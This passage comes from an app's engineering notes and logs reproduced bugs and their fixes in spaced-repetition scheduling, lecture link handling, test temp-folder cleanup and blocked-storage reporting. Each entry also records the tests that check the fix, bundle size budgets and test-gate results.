20/20, `ai-ui` 10/10, `audio` 10/10, `controls` 10/10, `workflow` 10/10,
`sync` 10/10, `annotations` 10/10 and `phone-ai-ui` 9/10 (the failure
above).

After the fixes, at abe38ba, `review` passed 20/20 in the same setting
(load 5–44, median 16), and `ai-ui` 6 runs and `phone-ai-ui` 1. Then another
full browser gate started on this machine beside the two suites, three ran
at once and memory ran out (1-minute load up to 129). The 10 runs in that
period failed on lost browser connections or navigation timeouts, or
reached the per-run limit; none failed on a check. Run one suite at a time
afterwards, starting only while no other browser gate ran and the load was
under 30, without the build loop: `phone-ai-ui` 10/10, `sync` 10/10 and
`ai-ui` 4/4, so 10 `ai-ui` passes in all (load 6–46, median 10).

The gate at abe38ba started with no other browser gate running
(1-minute load 5–15): `npm run check` passed (`audit:ai` 584/584, both
idle-connection tests included; `audit:ai-eval` 27 cases, hit@1 0.913),
and the full `npm run check:browser` passed all 13 suites on the first
attempt with no retries (`a11y` 114 axe runs with the empty allowlist,
499 structural checks). No app code changed: the startup entry is
622,935 bytes, the install route screens 688,842 bytes and the warm
tools 305,006 bytes in 8 files. CI passed the same 13 suites on the first
attempt.

Main (45826f7, the blocked-storage fixes #145) was then merged into the
branch at 8242fd7 rather than rebased, since the branch was already
pushed; only these append-only notes conflicted, and both sets of entries
are kept. On 2026-10-23 the gate passed again on the merged tree:
`npm run check` (`audit:ai` 600/600; startup entry 623,582 bytes, route
screens 690,571 bytes) and the full `npm run check:browser`, now 14 suites
with `storage-blocked`, all on the first attempt with no retries.

## Bugs reproduced on 2026-10-23: early reviews in Extra practice (#148)

Against main (d4a69cd), under the default Classic scheduler:

- A card with a 10-day interval, last reviewed a day ago and due in nine
  days, was graded Good in three Extra practice passes
  a minute apart. Its interval went to 25, 62.5 and 156.25 days, its
  repetitions to 5, 6 and 7, and it counted as Mastered. An early Hard gave
  12 days with ease 2.35, and an early Easy 32.5 days with ease 2.65.
  `intervalForRating` multiplied the stored interval by ease however
  recently the card was reviewed; `crunch` only labelled the attempt. FSRS
  gave 13, 14 and 14 days, because it uses elapsed time.
- Four quick passes took a new card to 1, 3, 7.5 and 18.75 days, and to
  Mastered.
- In Extra practice the rating buttons read "12 days", "25 days" and
  "1 mo" for that card. The notice said Extra practice "records attempts
  separately from daily limits", which read as if the schedule were
  untouched.
- Attempts did not record the rule they were graded under, so sync replay
  could not tell old grades from new ones.

An early Hard, Good or Easy is now graded from the time waited. That is a
card in review (an interval of a day or more) answered before its interval
has elapsed. It takes the larger of its prior interval and the time waited
times 1.2, ease or ease × 1.3, and keeps its ease and repetitions. Due and
overdue cards, learning steps, new cards, Again and FSRS are graded as
before. The wait is compared in whole milliseconds: a stored due time is
exactly the last review plus the rounded interval, so a due card never reads
as early. Crunch on cards that are not due raises an interval, and so the
Mastered count, only as far as the time waited earns, and an early grade
gives no repetition credit.

New attempts record `scheduleRule: 2`. The attempt normalizer keeps a valid
rule and stores none for older attempts, which replay under rule 1 and keep
their size; sync's attempt identity compares the normalized rule. The
rating preview grades at the time it is shown.

The notice now reads "Extra practice doesn’t use today’s limits. Your answers
still reschedule cards: the rating buttons show when each card comes back."
The issue proposed a second sentence, "A card you answer early keeps its
current interval." It was not used: six days into a 10-day interval Good
earns 15 days, and a card in its 10-minute step moves on to days.

How each is now checked:

- `src/lib/review.test.mjs` is new and runs in `audit:ai`, with 12 tests. On
  main it fails to load (there is no `REVIEW_SCHEDULE_RULE`). Without that
  import, 8 fail with main's values:
  - the probe `[25, 62.5, 156.25]`;
  - an early Hard at 12 days, ease 2.35 and repetitions 5;
  - six days in, 12, 25 and 32.5 days;
  - 6.5 days in, 25 days instead of 16.25;
  - the preview `{ hard: 12, good: 25, easy: 32.5 }`;
  - Mastered at 2 on both the tile and the Part ladder;
  - no `scheduleRule`;
  - a card made due by corrective review at 25 days.

  Four pass on main as guards: FSRS at 13, 14 and 14; due and overdue cards
  graded as before; new cards, learning steps and Again; and undo.
- `src/lib/profileSync.test.mjs`:
  - A rule-1 and a rule-2 grade of one card merge to the same card in either
    order. Main gives intervals 25 and 62.5 and keeps no rules.
  - An attempt whose rule an older build dropped is rebuilt under rule 1. On
    main the starting grade is already 25 days.
  - A rule-less attempt and the same attempt with rule 1 are one event, so a
    concurrent reschedule survives. It passes on main, which has no rule in
    the identity, and guards this branch against comparing the raw rule.
- `scripts/unit_audit.mjs`: the normalizer keeps 2 and 3, caps 5,000 at
  1,000, and stores no rule for a missing value, 0, 2.5 or "x". Main drops
  every rule.
- `src/lib/backup.test.mjs`: a rule-2 attempt keeps its rule through a v4
  round trip, and an older one restores without one. Main drops both.
- `audit:review` runs Extra practice by keyboard only on a fresh 393×852
  profile. It holds a 10-day card reviewed yesterday and a 30-day Mastered
  card, both on a Part 05 lecture; the audit presses Enter on Extra
  practice, then Space, then 3. It checks that:
  - the notice reads the new text, here under Classic and in the main flow
    under FSRS, and fits the 393 px layout viewport;
  - the buttons read "10 days" for the 10-day card and "1 mo" for the 30-day
    one;
  - the stored cards keep 10 and 30 days, `dueAt` lands exactly that far
    after the grade, and repetitions (4 and 5) and ease (2.5) are unchanged;
  - both attempts are marked `crunch` with `scheduleRule: 2`;
  - the Mastered tile stays at 1 and Part 05's row at "1/2 cards mastered";
  - the rule survives a reload followed by a saved settings change.

  Main fails first at the FSRS notice. Skipping each failed check in turn, it
  then fails at the Classic notice (the old text), the buttons
  (`["14 min · 1", "12 days · 2", "25 days · 3", "1 mo · 4"]`), the stored
  card (25 days, repetitions 5), the Mastered tile ("2") and Part 05 ("2/2
  cards mastered").
- `audit:responsive` inspects the Extra practice session (`review-crunch`) at
  all 11 viewports, including 320 px, 200% text and phone landscape.
  `audit:a11y` adds an `extra-practice` state. It is scanned in Paper, Night
  and Contrast at 393×852 and 1280×800 (120 axe runs and 8 states in all) and
  checks that the notice fits the layout viewport. Before axe runs it turns
  off the body's decorative gradient, so axe measures the notice's contrast:
  5.67, 7.11 and 8.56 to 1. Both suites also pass on main; a nowrap notice or
  a low-contrast one makes them fail. The review audit's own fit check had
  compared against `innerWidth` and passed a notice that did not wrap; it now
  measures the client width as well.

Found and not fixed here:

- Device sync (SYNC-001) across builds. Say a device on this build grades a
  card early, and a peer still on an older build folds the sync file and
  exports it. Folding it back against a baseline from before the grade keeps
  two copies of the one attempt. After a second exchange both devices hold a
  phantom attempt and a 62.5-day card. Main already does this when two
  devices on one build grade the same card between syncs. Update every
  device before importing sync files.
- A tab on a build from before #148 strips `scheduleRule` from the attempts
  it saves, until it reloads after the update. The next merge on the new
  build reads those attempts as rule 1 and can rebuild an early-graded card
  at its multiplied interval.
- Under FSRS, early grades still add repetitions. Two quick Crunch passes
  count the probe card as Mastered (14 days).
- The rating buttons are named "Rate Again" to "Rate Easy", so VoiceOver does
  not read their intervals. The status line after a grade does: "Rated Good:
  next review in 10 days."
- The accessibility audit never measures contrast for text sitting directly
  on the body's gradient: axe reports it as incomplete, and the audit reads
  only violations. The visual, controls, AI tutor, On-device Lite, Mermaid
  and workflow audits compare page width with `innerWidth` on
  phone-emulated pages, where it grows with overflow.

Budgets (`npm run size`, against main d4a69cd built the same way): entry
623,709 bytes (main 623,582); the HTML loads 653,660 bytes of JavaScript
(main 653,122); install 690,627 bytes in 41 files (main 690,571); warm tools
unchanged at 305,006.

Gate on the branch (c0767de, Node 26.12.1): `npm run check` passed
(`audit:ai` 615/615; `audit:ai-eval` 27 cases, hit@1 0.913). The full
`npm run check:browser` passed all 14 suites on the first attempt, with no
retries, in 14 minutes at a load average of 2 to 5 (`review` 45.6 s,
`responsive` 142 s, `a11y` 62.4 s).

## Bugs reproduced on 2026-10-23: lecture links (#150)

Against a fresh build of main (45826f7; its app source is identical to
d4a69cd's), served by the real Lumen server on a random port, with Chrome at
393×852:

- A link to a section of another lecture opened the lecture at its top. On
  `notes/01-advanced-curriculum-coverage-audit.md`, the link
  `README.md#all-parts` opened README with `.reader-scroll` at scrollTop 0.
  The `#all-parts` heading was 2,154 px below the top of the reading view,
  and focus was on `MAIN#main-content`.
- A link to a section of the same lecture replaced the route. An
  `<a href="#all-parts">` in the Reader, by click and by Enter, set the URL
  to `/#all-parts` and showed Home.
- Teaching Mode's lecture links left the app. On `notes/README.md`, in
  Teaching Mode, the link `part-01-foundations/README.md` navigated the whole
  page to `/part-01-foundations/README.md`. That returned 404 with the app
  shell gone, and a Home Screen app has no back button. With page offline
  emulation it was the same 404: that emulation does not reach the service
  worker, which passed the server's 404 through.

One rule now decides every link for the Reader, Teaching Mode and the link
audit: `linkTarget(currentPath, href)` in `src/lib/links.js`. It names a
lecture and a heading, an in-page heading, or "not a document", and it
returns nothing for a link with a leading URL scheme, which stays the
browser's to follow (`http(s)` links open in a new tab, `mailto:` and `tel:`
go to the system). Fragments are percent-decoded, and a malformed escape
keeps its raw text. `headingAnchors` and `documentAnchorIds` moved into
`links.js` from the warm link audit, which re-exports the same function, and
`teachingSlideForAnchor` gives the slide that holds a heading and the
heading's position on it. Lectures saved with CRLF line endings now get
heading ids. Before, a `##` line ending in a carriage return failed the
heading match, so the audit flagged every anchored link in them.

In the Reader, a link to another lecture opens it with the heading at the top
and focused. A `#fragment` link, or `this-file.md#fragment`, scrolls to the
heading and focuses it without touching the route. That works on a phone with
no sheet open and with the outline sheet open, where the sheet closes and
hands focus to the heading. A fragment no heading has, `#` and `#top`
included, stays put and shows "That section isn't in this lecture." Any other
relative link (an image, a page, `?q`, `//host`) stays in the app and shows
"That link isn't a lecture or note, so it can't open here." Headings get
`tabindex="-1"` before they scroll. On phones (up to 980 px) a focusable
element has a 75 px `scroll-margin-top`, so section landings, AI citation
landings included, now sit 75 px below the top of the reading view instead of
30 px. At 393×852 the heading is fully visible just under the reader toolbar.

In Teaching Mode one delegated click handler on the slide applies the same
rule. A heading in this lecture shows the slide that holds it and takes
focus, also when it is on the slide already shown; Space still narrates from
that focused heading. Another lecture closes Teaching Mode and opens in the
Reader at its heading, once Teaching Mode has unmounted. Opened in the same
click, the lecture left focus on the Teach button, because App's heading
focus ran while the reader was still inert under the dialog. A missing
heading or a link that is not a document shows the same notices, and
Teaching Mode stays open.

The link audit classifies with `linkTarget`, so a link it calls valid is a
link the app opens. Its verdicts change only on unusual hrefs:

- percent-encoded fragments are decoded (`b.md#real%2Dsection` is valid now);
- a second `#` belongs to the fragment (`b.md#x#y` names the anchor `x#y`);
- relative non-documents that main skipped are now reported as not a
  document: `readme#intro.md`, `//[a.md`, and relative links containing a
  colon, such as `figure.png#fig:1`.

The real notes' 259 links all keep their verdicts. The change adds no profile
field and no CSS, and leaves `App.jsx` and `markdown.js` alone.

How each is now checked, with the branch's final scripts run against a
pristine main build (d4a69cd; its app source is identical to 97d3e2e's in the
files this change touches):

- `src/lib/linkAudit.test.mjs` adds tests for:
  - `linkTarget`: its shapes, decoding, and scheme and non-document hrefs;
  - its agreement with `documentAnchorIds` and the audit;
  - the Teaching Mode slide mapping, including a slide split inside a code
    fence;
  - CRLF headings;
  - a guard for the audit's in-page missing-anchor finding.

  On main the file fails to load: "The requested module './links.js' does
  not provide an export named 'headingAnchors'".
- `scripts/workflow_audit.mjs` adds a lecture-link block. It runs in its own
  browser context at 393×852 with reduced motion and a seeded note,
  `custom/link-fixture.md`. On main every earlier check passed and the block
  failed with 40 lines. In the Reader:
  - (a) from the coverage audit, `README.md#all-parts`: focus on `MAIN`, the
    heading 2,171 px down, scrollTop 0;
  - (b) the in-page "Jump to second": the hash became `#2-second-section`
    and Home was shown;
  - (c) "Missing" and "Top": no notice, the hash changed, Home;
  - (d) "Third by file name": focus on the H1 at the top and no jump, because
    the Reader reopened the same note without its fragment;
  - (e) Enter on "Jump to detail": Home;
  - (f) "Figure": the click loaded `/figure.png`;
  - (g) a jump with the outline sheet open: Home.

  In Teaching Mode:
  - (a) and (b), slide jumps: Teaching Mode closed and Home was shown;
  - (c) Space after a jump: no heading had focus;
  - (d) a missing heading: no notice, Home;
  - (e) "Figure": the click loaded `/figure.png`;
  - (g) `README.md#all-parts`: the click loaded `/README.md#all-parts`;
  - (h) a lecture link under page offline emulation: a main-frame navigation
    request for `/part-01-foundations/README.md`, and the app shell gone.

  The Teaching Mode guard (f), an `https` link left to the browser in a new
  tab, passed before and after.
- `scripts/a11y_audit.mjs` adds the state `teaching-mode-link-jump`: Teaching
  Mode after an in-page link, scanned by axe in Paper, Night and Contrast at
  393×852 and 1280×800 with the allowlist empty. Built-in lectures have no
  in-page links, so the state injects the link itself; the workflow audit's
  seeded note covers an authored link. The state uses
  `notes/part-05-supervised-learning/03-trees-and-ensembles.md` and jumps to
  the first section that holds tabbable content, which is a diagram. It waits
  until the diagram has drawn before axe runs. On main it reports "the state
  could not be scanned" in all six (Waiting for selector
  `.teach-mode .teaching-markdown h2:focus` failed).

Page offline emulation does not reach the service worker, so the offline case
does not rest on an emulated failure. Its proof is that no main-frame
navigation request is issued, with the app shell still there.

Found and not fixed here. The first two are added to #98's scope:

- A Teaching Mode slide taller than its scroller, with nothing tabbable on
  it, fails axe `scrollable-region-focusable` (`.teach-stage` on phones,
  `.teach-card` on desktop). An example is slide 4 of the Part 5
  linear-regression lecture, reached with "Next section" on main. It is why
  the new state does not use that lecture.
- Teaching Mode table headers fail axe `color-contrast` in Paper (1.17:1,
  `#172035` on `#202d46`) and Contrast (1.52:1, `#000` on `#202d46`). An
  example is slide 9 of `02-classification-models.md`, reached with "Next
  section" on main. The new state relies on its first qualifying section not
  being a table.
- A workflow flake outside this change: "clicking a facet chip did not focus
  its Part" (the advanced-search flow in `workflow_audit.mjs`) failed 2 of 20
  runs during this work. This branch does not touch it.

Follow-ups, not in this change:

- `#` and `#top` could scroll to the top of the lecture instead of showing
  the notice.
- Teaching Mode could stay open when a link names a document App cannot open.
- Space could narrate from any non-control slide target.
- Jumps could open a closed `<details>` that holds the heading.
- One shared link dispatch before #158 hooks both handlers.

Budgets (`npm run size` and `audit:app`, against main 97d3e2e, both built
here): the startup entry is 623,709 bytes on both, +0, with 126,291 bytes of
headroom. The install route screens are 692,990 bytes against 690,627
(+2,363: the Reader chunk 82,089 against 80,882, +1,207, and the `links`
chunk 1,408 against 252, +1,156), with 207,010 bytes of headroom. The warm
tools are 304,647 bytes against 305,006 (−359, since `documentAnchorIds`
moved out of the warm link audit). `src/lib/content.js` dropped an unused
re-export of `resolveDocumentLink`; otherwise rolldown would have pulled
`links.js` into the startup bundle.

Earlier full runs of `npm run check:browser` were taken before the branch was
rebased from d4a69cd onto main 97d3e2e, so before #148's Extra practice state
joined `a11y`. On the build before the final-review fixes, all 14 suites
passed on the first attempt with no retries. On the build after those fixes,
before the rebase, `a11y` (120 axe runs, empty allowlist) and `workflow`
passed with retries off. A full gate attempt on that build at a load average
of about 19 (other projects' builds and tests) failed in unrelated suites on
CDP protocol and navigation timeouts. It was stopped and is not evidence.

Gate on the branch (ff54025, rebased on main 97d3e2e, Node 26.12.1):
`npm run check` passed: the curriculum (notes) audit, the unit audit, scale
(5/5), storage, backup memory (plain 494 ms at 90 MB RSS; encrypted round
trip 155 ms at 65 MB RSS), `audit:ai` 620/620, `audit:ai-eval` (27 cases,
hit@1 0.913) and `audit:app`. `npm run check:browser` passed all 14 suites on
the first attempt with no retries and no "Passed only on retry", including
`audit:a11y` with 126 axe runs (WCAG 2.2 A/AA plus best practice), the empty
allowlist and 553 structural checks; it ran on ff54025 from a load average of
about 6 that peaked near 67 from other projects' builds and tests.

## Bugs reproduced on 2026-10-23: server tests leave a temp folder behind (#193)

Against main (97d3e2e), every run of the server tests left one
`lumen-server-test-dist-*` directory in the system temp folder: a plain
`npm run audit:ai` took this Mac's count from 193 to 194, and runs in other
worktrees took it to 200 the same day. `server/ai/server.test.mjs` made its
app-shell fixture with `mkdtemp` when the file loaded and never removed it.

The file now removes the fixture in an `after()` hook, so the fixture goes
whether the tests pass or fail, and also when writing it fails (see the
follow-up below). An interrupted run (Ctrl-C, SIGTERM, a cancelled CI job)
can still leave it.

How it is now checked: `server/ai/server.cleanup.test.mjs` runs
`server.test.mjs` in a child process with a private, empty temp folder,
once as it is and once with a preloaded test that always fails, and
requires the folder to be empty afterwards. On main both tests fail and
name the leftover ("server.test.mjs left lumen-server-test-dist-JbJf1p
after a passing run", and the same after a failing run). The check never
reads the real temp folder, which other runs (other worktrees, and
`audit:ai`'s own `server.test.mjs` process beside it) fill at any moment.
The child starts without the test runner's `NODE_TEST_*` variables: with
them, a nested `node --test` skips every file and exits 0, so a check built
that way passes on main. Each test also requires the child to have run
tests, and a child stopped by the check's 120 s bound names its signal and
error.

Gate on the branch (8b45059, rebased on main 986b759, Node 26.12.1):
`npm run check` passed (`audit:ai` 622/622, `audit:ai-eval` 27 cases,
`audit:app`), and `npm run check:browser` passed all 14 suites on the first
attempt with no retries, at a load average of about 11 to 14. A plain
`npm run audit:ai` on the branch left the real temp folder's count at 200.
The directories main already left are not removed; delete them by hand when
no test run is active.

### Follow-up on 2026-10-23: a failed fixture build (#193)

The first version of the fix left one leak open. The fixture's `index.html`
is written while the file loads, before its first test starts. node:test
rethrows a failure there and runs no hook, so the directory stayed. A preload
that makes that write reject reproduced it on main (986b759) and on the first
fix (6d820b7): the child exited 7 with "forced fixture write failure" and
left its `lumen-server-test-dist-*` (`lumen-server-test-dist-4fm6Yh` on
6d820b7).

The write's own `catch` now removes the directory before rethrowing. A
`before()` hook was tried first and rejected. When a test is registered ahead
of the file's hooks, as the failing-run check's preload does, node:test ran
the root `after()` while `before()` was still creating the folder. It never
ran `after()` again, so the folder leaked.

`server/ai/server.cleanup.test.mjs` gains a third test whose preload makes
the fixture write reject. It requires a failing exit, the thrown error's own
line (`Error: forced fixture write failure`) and an empty folder. The
preload's source cannot match that line, which matters: the task review
found that an unanchored pattern let a preload with a typo, or a read-only
`writeFile`, pass. On 6d820b7 the new test fails at the leftovers assertion
while the first two pass; on main all three fail there.

Gate on c4a9b89 (Node 26.12.1): `npm run check` passed (`audit:ai` 623/623,
`audit:ai-eval` 27 cases, `audit:app`), and a plain `npm run audit:ai` left
the real temp folder's count unchanged, at 203. No browser suite loads the
server test files: `scripts/check_browser.mjs` imports `server/server.mjs`,
and no audit imports a test file. The browser gate was therefore not re-run
locally; CI runs the full gate on the pull request.

## Bugs reproduced on 2026-10-23: Storage health under blocked storage (#147)

Against main (97d3e2e; main 986b759 leaves these files unchanged), with
Chrome's own cookie blocking set in the profile as `audit:storage-blocked`
does, at 393×852 and 1280×800:

- Every Cache Storage call (`keys`, `open`, `has`, `match`, `delete`) was
  refused with a `SecurityError`. `navigator.storage.estimate()` still
  answered (a 10 GB quota, 0 B used), reading `localStorage` threw a
  `SecurityError` and `indexedDB.open` failed with an `UnknownError`.
- Settings → Storage health showed the browser's own sentence, "Failed to
  execute 'keys' on 'CacheStorage': An attempt was made to break through the
  security policy of the user agent.", in a `role="status"` paragraph
  inserted already filled. `refresh()` awaited one `Promise.all` in which the
  Cache Storage count had no catch. The refusal therefore also threw away the
  estimate, so the panel read "Browser quota estimate unavailable", and the
  workspace budget, so it read "0 B / 0 B" and "Whiteboards 0 B · 0/0".
  "Offline assets 0 B · 0 files" read as if it had been measured.
- Any other failure showed its own text the same way: an injected
  `NotAllowedError` printed "lumen-raw-147 NotAllowedError".
- Review found a second false zero. With IndexedDB blocked, the budget
  summary answered with an empty fallback ledger. Once the panel no longer
  failed as a whole, it read "2 B / 20.0 MB" and "Study profile 0 B" for a
  workspace it could not measure, so study data still on the device would
  have read as 0 B.

Each measurement now settles on its own. A Cache Storage failure is
classified by its error name, never its text (`src/lib/storageFailure.js`):

- `SecurityError` and `NotAllowedError` read "This browser is not saving
  offline files on this device".
- `QuotaExceededError` reads "This browser has no room for more offline
  files".
- Anything else reads "Storage details are unavailable right now".

Each message adds one sentence on what still works (reading online, as usual,
during this visit) and what does not (offline lectures, and downloads such as
the On-device Lite model), in the #139 notice's tokens. It is announced once
per visit per kind, through a visually hidden status region that is on
screen empty first, is filled 250 ms after the message appears, and empties
5 s later. Refresh and reopening Settings do not repeat it.

A measurement that failed is never shown as a measured 0 B.
`getStorageBudgetSummary()` now rejects with `BUDGET_STATE_UNAVAILABLE` when
no budget ledger was measured, and the panel then reads the workspace, Study
profile and Whiteboards as "Not measured" and drops the workspace meter.
Offline assets reads "Not measured" when Cache Storage refused. A refused
quota estimate on its own keeps the plain "Browser quota estimate
unavailable" line, and a failed On-device AI model measurement leaves its row
out.

Where `caches` does not exist at all (an insecure context), nothing can be
stored offline, so Offline assets reads "0 B · 0 files", a real zero, and the
Install card explains the HTTPS requirement.

"Remove optional offline files" shows only Lumen's own reasons ("The server
could not be reached. Offline files were kept.", and its two siblings). Any
other failure gets a fixed sentence that counts what it had removed. Device
evidence records only the error's name, as `auto.cacheStorageError` and
`auto.storageManagerError`, and its Automatic checks show it ("Offline
caches: unavailable (SecurityError)").

Checks, each failing first:

- `src/lib/storageFailure.test.mjs` (4 tests) covers four things: kinds by
  name only (an `Error` whose message is a storage name, non-errors and a
  throwing `name` getter included), bounded names, the exact copy, and the
  cleanup sentences. It
  fails to load on main with `ERR_MODULE_NOT_FOUND`.
- `audit:storage-blocked` has three new cases, 13 in all.
  - "Storage health with blocked site data" runs at 393×852 and 1280×800
    under Chrome's cookie blocking. It first proves that Cache Storage
    really refuses. It then requires:
    - no browser text in the panel and the blocked message;
    - "Not measured" for offline assets and the workspace, while the quota
      estimate stays;
    - exactly one announcement, through a region that was empty first and
      clears after it, and none on Refresh (checked before Settings closes)
      or on reopening;
    - the message in the theme's tokens, with axe clean, in Paper, Night and
      Contrast;
    - a fit at 320 px with 200% text and in phone landscape;
    - device evidence recording `SecurityError` and no browser sentence.

    On main both sizes fail with "Storage health showed the browser's own
    error text: "…Failed to execute 'keys' on 'CacheStorage': An attempt was
    made to break through the security policy of the user agent.…"".
  - "Storage health with failing Cache Storage" runs in a working browser,
    where the panel must first show no message and measure both offline
    assets and the workspace. Once the service worker has stored this
    build's offline files, it makes the cleanup's server check fail with a
    `TypeError` carrying the marker and requires the toast "Optional cache
    cleanup failed. Offline files were kept." with no injected text. It then
    injects a `NotAllowedError`, a `QuotaExceededError` and a `TypeError`
    into Cache Storage, then a refused estimate alone. It requires each
    kind's message with no injected text, "Not measured", no message for the
    estimate alone with no stale announcement, and device evidence
    recording `NotAllowedError` for StorageManager. On main it now fails at
    the cleanup, with "a cleanup that failed on a browser error did not say
    that offline files were kept (toasts: ["Error: Optional cache cleanup
    failed: lumen-raw-147 Failed to fetch"])". Before that step was added, it
    failed on main with "after Refresh Storage health did not show “This
    browser is not saving offline files on this device”", because the panel
    showed "lumen-raw-147 NotAllowedError".
  - Until that step, no check drove a failed cleanup: the visual audit drives
    only the success toast. With the toast's old wording,
    `Optional cache cleanup failed: ${error.message}`, put back on the
    branch, the suite failed at that step alone, with the same message as on
    main.
  - On the branch before the budget fix, both blocked cases failed with "a
    workspace budget the blocked database could not measure was shown as
    measured: “2 B / 20.0 MB”".
  - Before the device-evidence change, the three cases failed with "the
    device-evidence report did not record Cache Storage's error name" or
    "…StorageManager's error name".
- `audit:storage` requires three results: a summary with IndexedDB and Web
  Storage both refused rejects with `BUDGET_STATE_UNAVAILABLE`, a working
  one resolves, and so does a working one from a fresh module, whose ledger
  cache is cold, as on a healthy browser's first read. Before the fix it
  failed with "Missing expected rejection: a workspace that could not be
  measured was summarized as a measured one". With every cold-cache read
  made to reject, as review tried, the cold read failed with the summary's
  own rejection: "StorageBudgetError: Lumen cannot safely measure the
  existing workspace while durable storage is unavailable.…" (code
  `BUDGET_STATE_UNAVAILABLE`).

Found and not fixed here:

- With IndexedDB refused but a Web Storage journal that holds a ledger, the
  workspace reads "Not measured" until something is saved that visit,
  because `getAllData()`'s fallback path does not cache the journal's
  ledger.
- If failures changed from one kind to none and back within the
  announcement's 5 s, that kind could be announced twice. The Settings notice
  has the same pattern. A stable refusal never does this.

Budgets (`npm run size`, against main 986b759 built the same way; b731975,
which the branch is rebased on, changes no app code): the
startup entry is 623,753 bytes against 623,709, +44, because the lazy
screens' preload list now names the shared `storageFailure` chunk. The
JavaScript the HTML loads is 653,704 bytes against 653,660. The install route
screens are 695,105 bytes in 42 files against 692,990 in 41, +2,115, with
204,895 bytes of headroom. The warm tools are unchanged at 304,647.

Gate on the branch (15e767d, rebased on main b731975, Node 26.12.1):
`npm run check` passed, with `audit:ai` 627/627 and `audit:ai-eval` 27 cases
(hit@1 0.913). `npm run check:browser` passed all 14 suites on the first
attempt with no retries and no "Passed only on retry": `storage-blocked` ran
13 cases with 18 axe runs, and `a11y` 126 axe runs with the empty allowlist.
The load average reached 14 from other agents' runs.

Before the rebase, the same full gate passed in the same way twice. The
first run was on 868c50c, before the final-review fixes, with `audit:ai`
624/624. The second was on b1c7781, the final code then. One post-rebase
attempt is not evidence. The Mac, lid closed and on battery, slept for 927 s
inside `audit:ai`, so three timing tests failed after about 925 s each. The
browser run that followed was stopped while the machine kept sleeping. The
gate above ran with the machine awake throughout.

## Bugs reproduced on 2026-10-26: a failed card is not asked again (#149)

Against main (97d3e2e), a read-only probe imported `review.js`:

- A card graded Again was due 14.4 minutes later, not 10. `gradeReviewItem`
  rounded every interval to 0.01 day, so the 10-minute step was 864,000 ms.
  The Again button read "14 min".
- Two seconds after the Again the queue was empty, so the session ended, and
  11 minutes later it was still empty: `queue before grading: 1; 2 s after
  "Again": 0 (session ends); due again at 2026-10-22T12:14:24.000Z; queue 11
  min later: 0`.
- In Extra practice every graded card joined the seen list the queue filters
  out, so a failed card never came back.
- The daily review limit sliced every due card that is not new, so a card
  failed on the last allowed review stayed hidden until tomorrow.

What changed:

- **Schedule rule 3.**
  - New attempts record `scheduleRule: 3`. Under it, an interval shorter than
    a day is stored to the minute, and its due time is the review time plus
    whole minutes.
  - Again gives `10 / 1_440` day, due exactly 600,000 ms later, reading
    "10 min", under Classic and FSRS.
  - Intervals of a day or more are byte-identical to rule 2.
  - Attempts at rule 2 or below replay with the 0.01-day step, so two tabs
    merging old and new attempts rebuild the same card.
  - Cards already stored at 0.01 day are not rewritten.
- **`learnAheadCards`** lists active cards in a step shorter than a day that
  come due within 20 minutes, earliest first.
- **The daily limit.**
  - A due step takes a review slot while one is left, and passes the daily
    review limit only when none is. A step always finishes today, and the
    queue never shows a card the limit will not let the learner grade.
  - Its grade still counts in the day's reviews.
  - Home, the hero, the badges and the daily plan still count only cards due
    now.
- **The retry state.**
  - When a daily session's queue is empty but a step is due within 20
    minutes, the session shows "1 card to retry · due in N min" with Retry
    now and End session, instead of "Session complete". The panel's heading
    takes focus, the header reads "1 · to retry", and the progress bar counts
    the pending card.
  - Retry now shows the card early. Failing it again asks again.
  - A step that comes due mid-session rejoins on the 30-second clock tick
    without hiding an answer already shown. While the panel shows, the card
    itself appears on the tick.
  - Each grade's polite status is composed once the grade has landed, so
    each step is announced once.
  - Undo hides the answer again when it restores the card on screen.
  - The session header's buttons are 44 px tall on phones.
- **Extra practice.** A card's first Again asks it once more, after the rest
  of the session. Undo keeps that second ask last.

How each is now checked (each new check was run against main 97d3e2e with
this branch's tests copied in):

- **`src/lib/review.test.mjs`.**
  - The file fails to load on main, which has no `LEARN_AHEAD_MINUTES`.
  - With the three new names stubbed, 9 of 21 tests fail with main's
    values:
    - the lapse at 0.01 day;
    - the current rule (2);
    - the preview's `again: 0.01`;
    - the step at 864,000 ms;
    - the Again button's "14 min";
    - `LEARN_AHEAD_MINUTES`;
    - the bypass of a spent limit (`[]`, not the two steps);
    - learn-ahead after the last allowed review;
    - admitted steps (`["fresh"]`, not `["fresh", "in-9"]`).
  - The walk-through test "every card the daily queue shows can be graded
    today" passes on main, whose slice had no such gap. It fails on this
    branch's earlier rule, under which steps never took a slot: 3 cards
    shown, 2 graded.
- **`src/lib/profileSync.test.mjs`:** a rule-2 and a rule-3 Again of one
  card merge to the same card in either order. Main gives `[0.01, 0.01]`.
- **`scripts/unit_audit.mjs`:** the lapse interval changes from `0.01` to
  `10 / 1_440`. Main fails there.
- **`audit:review`.**
  - The main flow's two steps that fail the last card now pass through the
    retry state.
  - Scenarios A to I, in a context whose page clock is advanced on demand
    and whose time zone sits near midday:
    - A, the only card failed: by keyboard, Undo, Retry now and the exact
      status log.
    - B, a step rejoining while another answer is revealed. The answer
      timer is kept.
    - C, the spent daily limit, with Home's count.
    - D to G, Extra practice's second ask, with undo chains and bury.
    - H, a pending card presented on the clock tick.
    - I, undo hiding the answer again.
  - On main the suite fails at its first new check, "failing the last card
    must offer to retry it".
- **`audit:a11y`:** a `review-retry` state, scanned in Paper, Night and
  Contrast at 393×852 and 1280×800 (six more axe runs, 132 in all after the
  rebase). On main its six
  passes report "could not be scanned".
- **`audit:responsive`:** a `review-retry` surface at all 11 viewports,
  including 320 px, 200% text and landscape (489 → 500 checks). On main it
  stops at the first viewport, waiting for the retry panel.

Assertions changed on purpose:

- `unit_audit`'s lapse interval.
- #148's `review.test.mjs`: the lapse, the current rule (now 3, with rule 2
  listed explicitly) and the preview's Again.
- #148's `review_audit`: "10 min · 1", and rule 3 on Extra practice
  attempts.
- Two #148 sync tests now pass `scheduleRule: 2` explicitly; their
  assertions are unchanged.
- The two main-flow steps that fail the last card now pass through the
  retry state.
- This branch's own slot-rule case now expects two cards.

Found and not fixed here:

- A step left from an earlier day, legacy 0.01-day steps included, still
  passes a spent limit. That bound belongs to the day-boundary work the
  issue defers.
- A step graded past the limit counts in the day's reviews, so the hero can
  read "21/20 reviews".
- Under FSRS, a new card rated Hard or Good is in a 10-minute learning step
  and is offered as "1 card to retry".
- A tab still on the #148 build that replays a rule-3 attempt stores the
  0.01-day step until it reloads.

Budgets (`npm run size`, against main bb2467f built the same way):
- entry 623,762 bytes (main 623,753);
- the HTML loads 654,386 bytes of JavaScript (main 653,704);
